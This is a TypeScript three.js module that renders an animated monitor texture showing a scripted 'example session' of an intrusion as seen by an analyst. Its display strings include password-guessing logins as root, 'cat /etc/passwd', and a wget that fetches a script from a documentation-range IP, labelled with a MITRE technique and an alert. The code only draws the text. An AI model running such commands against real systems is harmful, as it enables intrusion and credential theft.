import * as THREE from "three";

const LINES: [time: string, text: string, tone: "ink" | "muted" | "danger" | "accent"][] = [
  ["02:14:07", "login failed   root / 123456", "muted"],
  ["02:14:09", "login failed   root / password", "muted"],
  ["02:14:12", "login accepted root / admin", "danger"],
  ["02:14:31", "whoami", "ink"],
  ["02:14:38", "cat /etc/passwd", "ink"],
  ["02:15:02", "wget http://203.0.113.7/x.sh", "danger"],
  ["02:15:02", "T1105 ingress tool transfer", "accent"],
  ["02:15:03", "alert sent", "accent"],
];

const W = 1272;
const H = 720;

export type Palette = Record<"bg" | "surface" | "ink" | "muted" | "danger" | "accent", string>;

/** The analyst's monitor: an example session, one line at a time. */
export function createScreen(palette: Palette, font: string) {
  const canvas = document.createElement("canvas");
  canvas.width = W;
  canvas.height = H;
  const ctx = canvas.getContext("2d")!;
  const texture = new THREE.CanvasTexture(canvas);
  texture.colorSpace = THREE.SRGBColorSpace;
  texture.anisotropy = 8;
  let drawn = -1;

  return {
    texture,
    draw(progress: number) {
      const count = Math.round(progress * LINES.length);
      if (count === drawn) return;
      drawn = count;
      ctx.fillStyle = palette.surface;
      ctx.fillRect(0, 0, W, H);
      ctx.fillStyle = palette.ink;
      ctx.font = `500 38px ${font}`;
      ctx.fillText("web-01", 56, 86);
      ctx.fillStyle = palette.muted;
      ctx.font = `400 30px ${font}`;
      ctx.fillText("203.0.113.7", 232, 86);
      ctx.textAlign = "right";
      ctx.fillText("example session", W - 56, 86);
      ctx.textAlign = "left";
      ctx.globalAlpha = 0.25;
      ctx.fillRect(56, 122, W - 112, 2);
      ctx.globalAlpha = 1;
      LINES.slice(0, count).forEach(([time, text, tone], i) => {
        const y = 188 + i * 64;
        ctx.fillStyle = palette.muted;
        ctx.fillText(time, 56, y);
        ctx.fillStyle = palette[tone];
        ctx.fillText(text, 248, y);
      });
      texture.needsUpdate = true;
    },
  };
}
